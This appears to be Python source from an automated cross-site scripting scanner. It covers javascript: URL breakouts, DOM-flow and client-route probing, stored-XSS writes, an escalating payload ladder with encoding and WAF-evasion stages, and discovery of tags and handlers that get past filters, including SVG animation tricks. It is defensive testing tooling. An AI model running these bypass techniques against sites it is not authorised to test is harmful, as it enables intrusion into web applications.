        The parameter is server-side validated (a post id, a numeric key…), so
        the canary never survives long enough to be found in a response. The
        vulnerability does not depend on reflection: the page interpolates the
        accepted value into a ``javascript:`` pseudo-URL, and the browser
        evaluates that code when the element is followed. Detection therefore
        asks for the page's own shape, then reads the rendered document for a
        pseudo-URL that contains the value we sent.
        """
        # Re-request with a value the constraint accepts. A bare digit is the
        # most common shape (numeric id); when the page rejects that too, there
        # is nothing to render and the caller falls through to its diagnosis.
        probe_value = "1"
        _st, body, _hdrs, _fin = await self._inject(client, target, param, probe_value)
        if not body or probe_value not in body:
            return False
        # Locate the pseudo-URL that carries our value. A ``javascript:``
        # attribute is code, so the payload is code; the surrounding quotes
        # decide which quote has to be broken first.
        found = None
        for m in re.finditer(r"""(?is)(href|src|action|formaction)\s*=\s*(["'])""", body):
            attr_quote = m.group(2)
            close = body.find(attr_quote, m.end())
            if close < 0:
                continue
            value = body[m.end():close]
            if not value.lstrip().lower().startswith("javascript:"):
                continue
            if probe_value not in value:
                continue
            found = (m.group(1).lower(), attr_quote, value)
            break
        if not found:
            return False
        attr_name, _attr_quote, value = found

        marker = make_marker(hashlib.md5(param.encode()).hexdigest()[:8])
        # Which string literal is open where our value sits decides the breakout.
        js_quote = _js_string_open_at(value, probe_value)
        # The id the page already accepted becomes the payload's own prefix, so
        # the filter sees the shape it expects.
        payload = _js_url_payload(marker, js_quote, prefix=probe_value)

        ctx_enum = (
            InjectionContext.JS_STRING_SINGLE
            if js_quote == "'"
            else InjectionContext.JS_STRING_DOUBLE
            if js_quote == '"'
            else InjectionContext.JS_CODE
        )
        # A payload that carries its own percent-escapes (a ``javascript:``
        # breakout must keep ``%27``, ``%2b`` and ``%3E`` literal) has to reach
        # the wire byte for byte. Quoting it would turn ``%27`` into ``%2527``
        # and the target would receive a different string than the one built.
        finding = XSSFinding(
            url=_swap_query_param(target.url, param, payload, raw=True),
            parameter=param,
            method="GET",
            context=ctx_enum,
            payload=payload,
            evidence=(
                f"value is spliced into a javascript: URL on <{attr_name}> "
                f"({js_quote or 'code'} context); the browser evaluates it on "
                f"navigation, so the payload escapes the string and calls alert"
            ),
            browser_confirmed=False,
            impact="high",
            vulnerability_type="dom",
            confidence=0.85,
            marker=marker,
            payload_candidates=[payload],
        )
        await self._confirm_with_browser(
            finding, ContextAnalysis(context=ctx_enum, confidence=0.8)
        )
        if not finding.browser_confirmed:
            # Following a javascript: URL needs a user action the confirmer
            # cannot fabricate for every element, so an unclicked payload is
            # still a real splice.
            finding.evidence += " | javascript_url_sink"
            finding.verified_by = "static"
            finding.confidence = min(finding.confidence, 0.7)
        async with lock:
            self._add(result, finding)
            self._report_finding(finding, ContextAnalysis(context=ctx_enum))
        self._log(
            f"js_url {param}  value reaches a javascript: URL on <{attr_name}>", "info"
        )
        return True

    async def _page_scripts(
        self, client: HttpClient, body: str, page_url: str
    ) -> List[str]:
        """Fetch the page's own same-origin ``<script src=…>`` bodies.

        Delegates to :func:`fetch_page_scripts` with the per-scan cache, so the
        discovery pass and the DOM-flow pass read each bundle once between them.
        """
        cache = getattr(self, "_script_cache", None)
        if cache is None:
            cache = self._script_cache = {}
        return await fetch_page_scripts(client, body, page_url, cache)

    async def _dom_flow_finding(
        self,
        client: HttpClient,
        target: ScanTarget,
        param: str,
        body: str,
        result: ScanResult,
        lock: asyncio.Lock,
    ) -> bool:
        """Report DOM XSS when *param* reaches a sink through page script.

        Only fires for a flow whose source is a URL parameter that this
        parameter actually is - a page reading ``location.search`` for
        ``?search=`` proves nothing about ``?q=``. The finding is confirmed in
        the browser by loading the page with the payload in the parameter,
        which is exactly how an attacker would deliver it.
        """
        if not (self.config.use_browser and self.browser.available):
            return False
        external = await self._page_scripts(client, body, target.url)
        flows = analyze_dom_flows(body, external)
        search_flows = [f for f in flows if f[0] == "location.search"]
        if not search_flows:
            return False
        # The script decides which query key it reads; if it names one, the
        # flow only applies to that key.
        script_src = body + "\n" + "\n".join(external)
        keys = set(re.findall(r"""\.get\(\s*['"]([^'"]+)['"]""", script_src))
        script_src_keys = set(re.findall(r"""\.get\(\s*['"]([^'"]+)['"]""", body))
        if (keys or script_src_keys) and param not in (keys | script_src_keys):
            self._log(
                f"dom    {param}: page reads {sorted(keys | script_src_keys)}, not this key",
                "debug",
            )
            return False

        marker = make_marker(hashlib.md5(param.encode()).hexdigest()[:8])
        finding = fragment_dom_finding(target.url, body, marker=marker, external_js=external)
        if not finding:
            return False

        # The fragment variant is built for a "#..." delivery; this parameter
        # is delivered in the query string, so rebuild the URL around it.
        payload = finding.payload
        base = target.url.split("#")[0]
        finding.url = _swap_query_param(base, param, payload)
        finding.parameter = param
        finding.context = InjectionContext.HTML_TEXT
        finding.evidence = (
            f"DOM taint: location.search[{param}] reaches sink(s) "
            f"{sorted({s for _, s, _ in search_flows})}; {finding.evidence.split('; ', 1)[-1]}"
        )

        await self._confirm_with_browser(finding, ContextAnalysis(context=InjectionContext.HTML_TEXT))
        if not finding.browser_confirmed:
            finding.evidence += " | static_dom_only"
            finding.verified_by = "static"
            finding.confidence = min(finding.confidence, 0.8)
        async with lock:
            self._add(result, finding)
            self._report_finding(finding, ContextAnalysis(context=InjectionContext.HTML_TEXT))
        return True

    async def _scan_client_route(
        self,
        client: HttpClient,
        target: ScanTarget,
        param: str,
        result: ScanResult,
        lock: asyncio.Lock,
    ) -> None:
        """Prove a parameter the client router reads, in the browser.

        A hash route never reaches the server: ``/#/search?q=…`` sends only
        ``/``, so there is no echo to classify and no reflection to confirm.
        The bundle proved the router reads this key; the browser is then the
        only honest oracle - it loads the route with the payload in the
        fragment and reports whether the payload ran. No static claim is made
        when no browser is available, because nothing else can make one.
        """
        if not (self.config.use_browser and self.browser.available):
            self._log(f"dom    {param}: client route needs a browser", "debug")
            return
        # A client route is a guess about where the sink is: the bundle proves
        # the router reads the key, not that the value reaches markup, and most
        # guesses never fire. A stored sink is the opposite - the payload was
        # written and read back, and the browser is only being asked to execute
        # what is already known to be there. A route probe is therefore always
        # speculative: it asks before it builds anything, and it stops at the
        # reserve, which is what keeps the last navigations of the host for a
        # sink the wire already proved. The navigation itself is charged once,
        # by ``confirm``.
        # Routes are answered one after another on the host, and a run of
        # routes with nothing to show spends the budget a later route needed.
        # The budget is small enough to have no room for that, so a probe stops
        # once its own key has been tried ``_ROUTE_ATTEMPT_ALLOWANCE`` times
        # without a browser confirmation naming our marker. Every confirmation
        # costs a navigation whether it fires or not, and an error route reports
        # its key whether or not the value lands in markup: counting by key is
        # what keeps the same dead route from being asked eight times.
        host = urlparse(target.url).netloc
        key = (host, param)
        attempts = self._route_attempts.get(key, 0)
        if attempts >= _ROUTE_ATTEMPT_ALLOWANCE:
            self._log(
                f"dom    {param}: already probed without a confirmation",
                "debug",
            )
            return
        self._route_attempts[key] = attempts + 1
        # A speculation may never spend every slot of the host. The reserve is
        # half the remaining budget rather than a fixed number: a fixed floor on
        # a generous host is the whole budget, which leaves nothing for the sink
        # the reserve existed for, while on a small host half still leaves room
        # for the route that actually fires.
        reserve = _probe_reserve(self.browser, target.url)
        if not self.browser.can_spend(
            target.url, speculative=True, reserve=reserve
        ):
            self._log(
                f"dom    {param}: confirmation budget reserved for stored sinks",
                "debug",
            )
            return
        seed = f"{target.url}{param}"
        marker = make_marker(hashlib.md5(seed.encode()).hexdigest()[:8])
        # One payload, not a ladder. A reflected parameter shows which context
        # the value lands in and the ladder is chosen from that echo; a client
        # route shows nothing - the server never sees the fragment - so there is
        # no evidence to pick a family from. The generic markup payload is the
        # only choice that is not a guess, and a second guess would spend a
        # navigation that an evidence-backed stored confirmation needs: the
        # per-host budget is what decides whether those get confirmed at all.
        payload = route_probe_payload(marker)
        url = set_hash_query_param(target.url, param, payload)
        try:
            br = await asyncio.wait_for(
                self.browser.confirm(
                    url,
                    context_hint=InjectionContext.HTML_TEXT.value,
                    payload=payload,
                    marker=marker,
                    speculative=True,
                    reserve=reserve,
                ),
                timeout=_CONFIRM_DEADLINE,
            )
        except asyncio.TimeoutError:
            self._log("browser confirm stalled - moving on", "debug")
            return
        if not br.confirmed:
            self._log(f"dom    {param}: route read but no payload fired", "debug")
            return
        finding = XSSFinding(
            url=url,
            parameter=param,
            method="GET",
            context=InjectionContext.HTML_TEXT,
            payload=payload,
            evidence=(
                f"DOM taint: the client router reads {param} from its own "
                f"query string and the value reaches a sink | browser:{br.detail}"
                + (f" [{br.dialog_message[:80]}]" if br.dialog_message else "")
            ),
            browser_confirmed=True,
            vulnerability_type="dom",
            verified_by="browser",
            confidence=0.97 if br.marker_echoed else 0.85,
            marker=marker,
            trigger=br.trigger,
        )
        async with lock:
            self._add(result, finding)
            self._report_finding(
                finding, ContextAnalysis(context=InjectionContext.HTML_TEXT)
            )

    async def _scan_href_context(
        self,
        client: HttpClient,
        target: ScanTarget,
        param: str,
        result: ScanResult,
        lock: asyncio.Lock,
    ) -> bool:
        """Prove a URL-attribute injection the scheme ladder cannot.

        A value spliced into ``href`` / ``src`` is normally hijacked by changing
        its scheme to ``javascript:``. That only runs once the element is
        activated, and a canonical link, a preload or a stylesheet is never
        clicked. The attribute is still a quoted attribute on a real element,
        so the value can leave the URL grammar entirely and declare a handler
        on that element instead. The technique is assembled here rather than
        ranked in the ladder because it succeeds or fails as a whole: half of
        it (a shortcut with a broken call) is inert, so a partial payload must
        not be reported as the finding.
        """
        if not self.config.use_browser or not self.browser.available:
            return False
        # The page is analysed with a known value in the parameter, not with
        # whatever the target URL happens to carry: a seed without a query
        # string (``/`` plus a guessed name) reflects nothing, and the context
        # of the attribute the value lands in is the whole premise of this
        # route.
        canary = "ixhcanary9"
        st, body, _hdrs, final = await self._inject(client, target, param, canary)
        if not st or not body or canary not in body:
            return False
        if not (self.config.use_browser and self.browser.available):
            # Nothing to prove it with. Adding it anyway would put an
            # unverified lead in the report for every ``href`` parameter.
            return False
        hit = analyze_marker(body, canary)
        ctx = hit.context
        if ctx not in (
            InjectionContext.HTML_ATTR_HREF,
            InjectionContext.HTML_ATTR_SINGLE,
            InjectionContext.HTML_ATTR_DOUBLE,
        ):
            return False
        quote = hit.quote_char or (
            "'" if ctx == InjectionContext.HTML_ATTR_SINGLE else '"'
        )
        marker = make_marker(secrets.token_hex(4))
        payloads = _attribute_shortcut_payloads(marker, quote)
        for payload in payloads:
            # The assembled payload must reach the page verbatim: a handler
            # whose quotes were rewritten is a different, inert string.
            st2, body2, hdrs2, final2 = await self._inject(
                client, target, param, payload
            )
            async with lock:
                result.stats.payloads_sent += 1
            if not st2 or payload not in (body2 or ""):
                continue
            finding = XSSFinding(
                url=final2 or target.url,
                parameter=param,
                method=target.method,
                context=ctx,
                payload=payload,
                evidence="attribute_shortcut: handler declared on the element",
                vulnerability_type="reflected",
                confidence=0.8,
            )
            finding.marker = marker
            finding.verified_by = "reflection"
            await self._confirm_with_browser(
                finding, ContextAnalysis(context=ctx), marker=marker
            )
            if not finding.browser_confirmed:
                continue
            async with lock:
                added = self._add(result, finding)
                if added:
                    self._report_finding(finding, ctx)
            if added:
                return True
        return False

    async def _scan_source_dom(
        self,
        client: HttpClient,
        target: ScanTarget,
        result: ScanResult,
        lock: asyncio.Lock,
    ) -> None:
        """DOM XSS whose source is a browser-owned value (referrer/name/cookie).

        A page like ``eval(document.referrer)`` is invisible to parameter
        scanning: no query drives it. Fetch the document once, and if a seedable
        source reaches a sink, prove it by planting the payload in the browser.
        """
        key = target.url.split("#")[0]
        async with lock:
            if key in self._source_dom_done:
                return
            self._source_dom_done.add(key)

        status, body, _hdrs, final = await client.request("GET", target.url)
        if not status or not body:
            return

        # The sink usually lives in the bundle, not in the document: an SPA
        # ships an almost empty shell and every component arrives in a
        # ``<script src>``. Analysing only the document would see nothing.
        external = await self._page_scripts(client, body, target.url)
        finding = dom_source_finding(
            # The document that carries the fragment, not the response URL: a
            # fragment never reaches the server, so ``final`` is the origin and
            # confirming against it would load a different page than the one
            # being scanned.
            target.url,
            body,
            marker=make_marker(str(id(target))[-8:]),
            external_js=external,
        )
        if not finding:
            return
        self._log(
            f"dom-src  {finding.parameter} -> {finding.payload[:40]!r}", "info"
        )

        ctx = ContextAnalysis(
            context=InjectionContext.URL_FRAGMENT,
            confidence=0.75,
            char_probe=None,
        )
        # This flow is evidence: its source is read by the page itself and its
        # sink is already named. Declaring it before confirming reserves the
        # navigation, so a route probe on the same host cannot spend it first.
        self.browser.note_seeded_pending(target.url, 1)
        try:
            await self._confirm_with_browser(finding, ctx, marker=finding.marker)
        finally:
            self.browser.note_seeded_confirmed(target.url)
        async with lock:
            self._add(result, finding)

    async def _scan_client_stored_target(
        self, target: ScanTarget, result: ScanResult, lock: asyncio.Lock
    ) -> None:
        key = target.url.split("#")[0]
        async with lock:
            if key in self._client_stored_done:
                return
            self._client_stored_done.add(key)
        if not self.browser.available:
            self._log(f"stored-client skip {target.url[:60]} - browser off", "debug")
            return
        findings = await scan_client_stored(self.browser, target.url, log=self._log)
        async with lock:
            for f in findings:
                self._add(result, f)

    async def _scan_server_stored_target(
        self,
        client: HttpClient,
        target: ScanTarget,
        param: str,
        result: ScanResult,
        lock: asyncio.Lock,
        form_page: str = "",
    ) -> bool:
        # Structural fields gate the submission itself: overwriting the CSRF
        # token or the record id makes every request on this form fail, so the
        # stored pass on them says nothing about storage.
        if param.lower() in _STRUCTURAL_FIELDS:
            return False
        # A stored record is written *through* the handler and shown on the page
        # that carries the form. Which of the two is which cannot be assumed from
        # the action alone - a handler can share its path with its page and still
        # answer on a sub-path - so the page goes in the candidate list too. The
        # plugin fetches the form, recognises an in-place action from that markup,
        # and stops re-reading a record's own page.
        render = [target.source_url or target.url]
        if form_page and form_page not in render:
            render.append(form_page)
        # A read-only scan writes nothing here, so it registers nothing: a
        # registration is a statement that a record exists on the target, and
        # reporting a phantom record is as wrong as missing a real one. The pass
        # still runs, because the HTTP client refuses the write anyway.
        record = None
        if writes_allowed(self.config):
            # The record is registered before the plugin runs, not after a
            # finding comes back: a probe that the target stored and the scan
            # then failed to confirm is still a record on the target, and it is
            # the one most likely to be forgotten. What the response says about
            # its id is the only thing that can make the removal safe, so it is
            # read from this target's own probe response rather than
            # reconstructed from a pattern.
            record = client.note_write(
                surface=f"stored:{param}",
                create_url=target.url,
                method="POST",
            )

        def _note(create_url: str, body: str, headers: Dict[str, str], own_id: str = "") -> None:
            # The plugin reports the *final* url of its canary write; the delete
            # is built from it and from what the response itself named.
            if record is None:
                return
            record.delete_url = delete_url_from_response(
                create_url or target.url, body, headers, own_id=own_id
            )
            if not record.delete_url:
                record.reason = "the create response named no identifier"

        findings = await scan_server_stored(
            client,
            target.url,
            field=param,
            method="POST",
            base_data=target.data,
            render_urls=render,
            browser=self.browser,
            max_payloads=min(6, self.config.max_payloads_per_param),
            log=self._log,
            on_write=_note,
        )
        async with lock:
            for f in findings:
                # The stored pass writes through this form, so the record it
                # posted is what a reader needs to replay it.
                if target.data and not f.request_body:
                    f.request_body = dict(target.data)
                self._add(result, f)
        return bool(findings)

    # ------------------------------------------------------------------
    # the main engine
    # ------------------------------------------------------------------

    async def _scan_param(
        self,
        client: HttpClient,
        target: ScanTarget,
        param: str,
        result: ScanResult,
        baseline_waf: List[FilterType],
        lock: asyncio.Lock,
    ) -> None:
        uid = _uid(f"{target.url}{param}{time.time()}")

        # 1) Canary - is this parameter reflected at all?
        canary = f"ixc{uid}"
        st, body, hdrs, final_url = await self._inject(client, target, param, canary)
        # Kept before the reflection gate: a parameter can be dead as markup
        # and alive as a DOM source, and which one applies is decided below.
        response_body = body
        if st == 0:
            async with lock:
                result.diagnoses.append(
                    BlockDiagnosis(
                        reason=BlockReason.NETWORK_ERROR,
                        detail=f"inject failed {target.url}?{param}",
                    )
                )
            return
        if not _contains(body, canary):
            if target.source == "client_route":
                # The route never reaches the server, so there is nothing to
                # look for in the response. The bundle proved the router reads
                # this key; only the browser can say what it does with it.
                await self._scan_client_route(client, target, param, result, lock)
                return
            if st >= 400:
                # A parameter that is validated as a number, an id or a slug
                # rejects a canary outright, yet the page may still splice *any*
                # accepted value into executable code. Re-request with the shape
                # the page itself already accepted so the rendered document can
                # be analysed for a script sink before the parameter is written off.
                js_url = await self._js_url_finding(
                    client, target, param, result, lock
                )
                if js_url:
                    return
                _, diag = classify_filters(body, canary, hdrs, st, canary)
                diag.detail = f"param={param} {diag.detail}"
                async with lock:
                    result.diagnoses.append(diag)
                self._log(
                    f"block  {param}  status={st}  {diag.reason.value}", "info"
                )
            else:
                self._log(f"no reflection  {param}", "debug")
            dom = await self._dom_flow_finding(
                client, target, param, response_body, result, lock
            )
            if dom:
                self._log(f"dom    {param}  parameter reaches a sink via script", "info")
            return

        # 2) Character survival probe
        result.stats.reflections += 1
        probe = build_probe_string(uid)
        st_p, body_p, hdrs_p, _ = await self._inject(client, target, param, probe)
        char_probe = analyze_char_probe(param, uid, body_p or "")

        # 3) Context (HTML5 state machine over the reflection)
        hit = analyze_marker(body, canary)
        context = hit.context

        # 3b) Re-measure survival at the reflection we will actually attack.
        # One stacked probe cannot describe a parameter echoed in two places:
        # a metacharacter that survives in the attribute closes it, and the
        # stacked region stops being locatable. Measure the delimiter and the
        # break-out characters one request each, at the chosen offset.
        if body_p and hit.chosen_pos >= 0:
            verdicts = await self._measure_chars_at(
                client, target, param, uid, body, body_p, canary, probe, hit, result
            )
            if verdicts:
                char_probe = _merge_char_probe(char_probe, param, verdicts)

        ctx = ContextAnalysis(
            context=context,
            char_probe=char_probe,
            confidence=hit.confidence,
            quote_char=hit.payload_quote,
            tag_name=hit.tag_name,
            attr_name=hit.attr_name,
            csp=analyze_csp(hdrs_p or hdrs),
            notes=list(hit.notes),
            reflections=len(hit.occurrences),
        )

        # 4) Filters
        filters, diag = classify_filters(
            body_p or body, canary, hdrs_p or hdrs, st_p, probe
        )
        for f in baseline_waf:
            if f not in filters:
                filters.append(f)
        ctx.filters = filters
        ctx.reflection_snippet = _snippet(body_p or body, canary)

        self._log(
            f"reflect  {param}  ctx={context.label}  "
            f"filters={','.join(f.label for f in filters)}"
            + (f"  waf={ctx.csp and 'csp-strict' or ''}" if ctx.csp else ""),
            "info",
        )
        if self.config.verbose:
            self._log(
                f"chars allowed={''.join(sorted(char_probe.allowed_chars))!r} "
                f"blocked={''.join(sorted(char_probe.blocked_chars))!r}",
                "debug",
            )

        # 5) AngularJS template injection: the payload is compiled by ng-app,
        # not by the HTML parser, so the ordinary markup ladder never fires.
        # The expression is driven through the browser like any other DOM flow -
        # a compiler running the payload is observable as a dialog - and only
        # stays static when nothing executed.
        #
        # The *canary* body is used, not the probe body: the survival probe
        # carries markup characters that these apps reject outright, so it
        # comes back as an error page and the compiler is invisible there.
        ng = angular_template_finding(
            final_url or target.url,
            body,
            marker=make_marker(uid),
            parameter=param,
            headers=hdrs,
        )
        if ng:
            await self._confirm_with_browser(ng, ctx)
            if not ng.browser_confirmed and ng.payload_candidates:
                # Every direct-escape family was refused. The one construction
                # left is the pre-1.6 ``charAt`` overwrite, which runs its own
                # JavaScript after the rewriter has already been fooled - and is
                # the only family that still reaches ``window`` on an app that
                # undefined ``$eval`` and quotes its input.
                #
                # Skipped entirely when the page only *compiles*: an escape can
                # change what the parser emits, but nothing here calls the
                # result, so every statement family is dead on arrival and the
                # request budget is better spent saying so.
                if compile_only(body):
                    ng.notes.append(
                        "angular compile-only sink: $parse compiles the value "
                        "but the result is interpolated, never executed "
                        "(1+1 renders literally; {{…}} stays literal)"
                    )
                    self._log(
                        f"angular  {param}  compile-only sink, no execution path",
                        "info",
                    )
                else:
                    extra = [
                        mark_angular_payload(p, ng.marker) for p, _ in charat_payloads()
                    ]
                    ng.payload_candidates = extra + list(ng.payload_candidates)
                    await self._confirm_with_browser(ng, ctx)
            if ng.browser_confirmed:
                self._log(f"angular  {param}  ng-app compiled the payload", "info")
            else:
                ng.verified_by = "static"
                ng.notes.append(
                    "angular template injection: compiler present, no dialog observed"
                )
                self._log(
                    f"angular  {param}  ng-app compiler present (static)", "info"
                )
            async with lock:
                self._add(result, ng)
            return

        # 6) Escalation ladder
        found = await self._attempt_ladder(
            client, target, param, result, ctx, filters, uid, lock
        )

        if not found and context == InjectionContext.HTML_ATTR_HREF:
            # A URL attribute is trivially "vulnerable" on paper: any
            # ``javascript:`` value in an ``href`` whose other characters pass
            # is reported by the reflection oracle. Whether it *runs* depends on
            # the element, and a canonical link or a preload is never clicked -
            # so the ladder's verdict is a lead here, not a result. The opposite
            # move reaches the same interpreter: leave the URL grammar and
            # declare a handler on the element that carries the attribute, which
            # a shortcut can activate on an element that cannot be clicked.
            found = await self._scan_href_context(
                client, target, param, result, lock
            ) or found

        if not found:
            # The markup ladder exhausted this parameter. The page may still
            # carry it to a sink from its own script - an encoded reflection
            # says nothing about a value that a script reads from the URL and
            # writes into ``document.write`` or ``innerHTML``. That is DOM XSS
            # and it is decided from the script, not from the echo.
            dom = await self._dom_flow_finding(
                client, target, param, response_body, result, lock
            )
            if dom:
                self._log(f"dom    {param}  parameter reaches a sink via script", "info")
                return
            summary = BlockDiagnosis(
                reason=(
                    BlockReason.FILTERED_PAYLOAD
                    if char_probe.reflected
                    else BlockReason.NO_REFLECTION
                ),
                status=st,
                detail=(
                    f"param={param} context={context.value} "
                    f"filters={[f.value for f in filters]}"
                ),
                surviving_chars=sorted(char_probe.allowed_chars),
                blocked_chars=sorted(char_probe.blocked_chars),
                signals=[f.value for f in filters],
                suggestion=diag.suggestion,
            )
            async with lock:
                result.diagnoses.append(summary)
            self._log(
                f"blocked  {param}  ctx={context.value}  "
                f"filters={','.join(f.value for f in filters)}",
                "info",
            )

    async def _attempt_ladder(
        self,
        client: HttpClient,
        target: ScanTarget,
        param: str,
        result: ScanResult,
        ctx: ContextAnalysis,
        filters: List[FilterType],
        uid: str,
        lock: asyncio.Lock,
    ) -> bool:
        """Try base payloads, then encoding layers, then a WAF profile."""
        marker = make_marker(uid)
        limit = max(4, self.config.max_payloads_per_param)
        # Generate a wide pool and trim after the survival filter: the generator
        # orders by generic robustness, which puts markup-heavy payloads first.
        # On a target that encodes "<" those are all unusable, and a short limit
        # would leave the ladder with nothing but the two tag-less templates.
        pool = max(limit * 4, 24)

        stages: List[Tuple[str, List[str]]] = [
            (
                "base",
                generate_payloads(
                    ctx.context,
                    filters,
                    char_probe=ctx.char_probe,
                    aggressive=self.config.aggressive,
                    limit=pool,
                    marker=marker,
                    quote_char=ctx.quote_char,
                ),
            )
        ]

        blocked = set(filters) & _ENCODING_FILTERS
        if blocked and self.config.encoding_strategies:
            for level in (1, 2):
                stages.append(
                    (
                        f"encode-L{level}",
                        generate_payloads(
                            ctx.context,
                            filters,
                            char_probe=ctx.char_probe,
                            aggressive=self.config.aggressive,
                            limit=max(4, limit // 2),
                            marker=marker,
                            quote_char=ctx.quote_char,
                            encoding_level=level,
                        ),
                    )
                )

        if set(filters) & _WAF_FILTERS or FilterType.WAF_GENERIC in filters:
            waf_payloads = get_waf_payloads(filters)
            if waf_payloads:
                stages.append(
                    (
                        "waf-profile",
                        generate_payloads(
                            ctx.context,
                            filters,
                            aggressive=True,
                            limit=max(6, limit // 2),
                            marker=marker,
                            quote_char=ctx.quote_char,
                            waf_payloads=waf_payloads,
                        ),
                    )
                )

        tried_in_browser = False
        found_anything = False

        for stage_name, payloads in stages:
            if not payloads:
                continue
            # Drop candidates the measured character set rules out *before*
            # spending a request on them: a payload containing an encoded or
            # blocked character cannot execute, and sending it first only to
            # see it reflect buries the viable candidates behind it.
            payloads = _viable_candidates(payloads, ctx, limit=limit)
            if not payloads:
                continue
            if stage_name != "base":
                self._log(f"escalate {param} -> {stage_name}", "info")
            for payload in payloads:
                out = await self._probe_payload(
                    client, target, param, payload, ctx, filters
                )
                result.stats.payloads_sent += 1
                async with lock:
                    result.outcomes.append(out)

                if not (out.success and out.finding):
                    continue

                finding = out.finding
                browser_ok = self.config.use_browser and self.browser.available
                if not finding.browser_confirmed and browser_ok and not tried_in_browser:
                    # First reflection on this parameter: run the whole ladder
                    # in the browser once. The reflection oracle accepts
                    # JS-only breakouts that a browser rejects inside a live
                    # handler, so the primary payload is a lead, not a verdict.
                    tried_in_browser = True
                    finding.payload_candidates = [
                        p
                        for p in _viable_candidates(payloads, ctx)
                        if p != finding.payload
                    ]
                    if ctx.context != InjectionContext.HTML_ATTR_HREF:
                        await self._confirm_with_browser(finding, ctx, marker)

                async with lock:
                    if self._add(result, finding):
                        found_anything = True
                        self._report_finding(finding, ctx)

                if self.config.aggressive:
                    continue
                if not browser_ok:
                    return True
                if finding.browser_confirmed:
                    return True
                if ctx.context == InjectionContext.HTML_ATTR_HREF:
                    # A URL attribute is "vulnerable" on paper: any
                    # ``javascript:`` in an href whose other characters pass is
                    # reported by the reflection oracle. Whether it *runs*
                    # depends on the element, and a canonical link or a preload
                    # is never clicked - so the ladder's verdict is a lead here,
                    # not a result. The handler route reaches the same
                    # interpreter from an element that activates itself, and it
                    # is tried before the scheme candidates are spent on
                    # confirmations: the browser budget is what decides whether
                    # the decisive payload ever gets a turn.
                    if await self._scan_href_context(client, target, param, result, lock):
                        return True
                    await self._confirm_with_browser(finding, ctx, marker)
                # A lead with no execution anywhere in the ladder: the rest of
                # the bank would only repeat the same technique, so stop
                # instead of spending requests on it.
                return found_anything

        # Nothing in the bank survived. If the responses show that markup is
        # reaching the page (an allowlist, not escaping), learn *which* tags and
        # handlers this target permits instead of guessing: filters are always
        # incomplete against elements their author did not have in mind.
        if not found_anything:
            learned = await self._escalate_allowlist(
                client, target, param, result, ctx, filters, marker, limit, lock
            )
            if learned:
                return True
        return found_anything

    async def _escalate_allowlist(
        self,
        client: HttpClient,
        target: ScanTarget,
        param: str,
        result: ScanResult,
        ctx: ContextAnalysis,
        filters: List[FilterType],
        marker: str,
        limit: int,
        lock: asyncio.Lock,
    ) -> bool:
        """Discover which markup a filtering target accepts, then use it.

        The payload bank assumes either "everything passes" or "characters are
        encoded". A target that runs an allowlist is neither: ``<img>`` is
        removed while ``<math>`` passes untouched, and an event handler the
        blocklist has never heard of runs fine. Guessing which list is in play
        costs requests and mostly guesses wrong, so the list is *asked for*:
        one probe per tag and per handler, kept only when the exact string comes
        back. The combination that survives is assembled with the marker and
        handed to the ordinary confirmation path.
        """
        tag = self._allowlist_tags or await self._learn_surviving_tag(
            client, target, param, result, lock
        )
        if not tag:
            return False
        handler = await self._learn_surviving_handler(
            client, target, param, result, ctx, tag, marker, lock
        )
        if not handler:
            self._log(f"allowlist {param}: <{tag}> passes, no handler does", "info")
            # A filter that vets event names usually vets ``href`` the same way.
            # SVG animation sidesteps both: ``attributeName``/``values`` are
            # harmless-looking attributes, and the animator writes the scheme in
            # only after the filter has already finished with the markup.
            if await self._escalate_animated_attr(
                client, target, param, result, ctx, filters, marker, limit, lock
            ):
                return True
            return False
        self._allowlist_tags = tag
        self._allowlist_handler = handler

        for payload in _allowlist_payloads(tag, handler, marker, ctx):
            out = await self._probe_payload(client, target, param, payload, ctx, filters)
            result.stats.payloads_sent += 1
            async with lock:
                result.outcomes.append(out)
            if not (out.success and out.finding):
                continue
            finding = out.finding
            # The ladder is handed over as candidates so every learned variant
            # is refuted in order: whichever handler the page can actually fire
            # is not necessarily the first one assembled.
            finding.payload_candidates = [
                p
                for p in _allowlist_payloads(tag, handler, marker, ctx)
                if p != payload
            ][:limit]
            await self._confirm_with_browser(finding, ctx, marker)
            async with lock:
                added = self._add(result, finding)
                if added:
                    self._report_finding(finding, ctx)
            if added or finding.browser_confirmed:
                return True
        return False

    async def _escalate_animated_attr(
        self,
        client: HttpClient,
        target: ScanTarget,
        param: str,
        result: ScanResult,
        ctx: ContextAnalysis,
        filters: List[FilterType],
        marker: str,
        limit: int,
        lock: asyncio.Lock,
    ) -> bool:
        """Use SVG animation when every handler and ``href`` is filtered out.

        The filter judges attribute *names*: ``onbegin`` is removed and
        ``href`` is removed, while ``attributeName`` and ``values`` pass
        untouched. ``<animate attributeName=href values=javascript:…>`` is
        therefore a complete link once the animator runs - and the markup never
        contains a handler or an ``href`` for the filter to see.
        """
        candidates = _allowlist_attr_payloads(marker)
        probed = 0
        for payload in candidates:
            out = await self._probe_payload(client, target, param, payload, ctx, filters)
            result.stats.payloads_sent += 1
            async with lock:
                result.outcomes.append(out)
            if not (out.success and out.finding):
                continue
            finding = out.finding
            self._log(f"allowlist {param}: animated href survived", "info")
            finding.payload_candidates = [p for p in candidates if p != payload][:limit]
            await self._confirm_with_browser(finding, ctx, marker)
            async with lock:
                added = self._add(result, finding)
                if added:
                    self._report_finding(finding, ctx)
            if added or finding.browser_confirmed:
                return True
            probed += 1
            if probed >= 2:
                break
        return False

    async def _learn_surviving_tag(
        self,
        client: HttpClient,
        target: ScanTarget,
        param: str,
        result: ScanResult,
        lock: asyncio.Lock,
    ) -> str:
        """First element name the filter lets through verbatim.

        A tag that comes back unchanged is a tag the page will build. Two
        answers end the probe early: one that survives (use it) and one that
        proves markup is not merely escaped (a rejected request, or an escaped
        echo) - in which case there is no allowlist to learn from and the
        caller must not keep guessing.
        """
        for name in _TAG_CANDIDATES:
            probe = f"<{name} ixptag=1>x</{name}>"
            st, body, _h, _f = await self._inject(client, target, param, probe)
            if st == 0 or not body:
                continue
            if probe in body:
                self._log(f"allowlist {param}: <{name}> accepted", "info")
                return name
            if html.escape(probe) in body:
                # Characters are encoded here: allowlist discovery has nothing
                # to work with, and the character probe already covers it.
                return ""
            if st >= 400:
                # Rejected outright: this target filters rather than encodes,
                # keep walking the tag list.
                continue
        return ""

    async def _learn_surviving_handler(
        self,
        client: HttpClient,
        target: ScanTarget,
        param: str,
        result: ScanResult,
        ctx: ContextAnalysis,
        tag: str,
        marker: str,
        lock: asyncio.Lock,
    ) -> str:
        """First event handler the target lets through inside *tag*."""
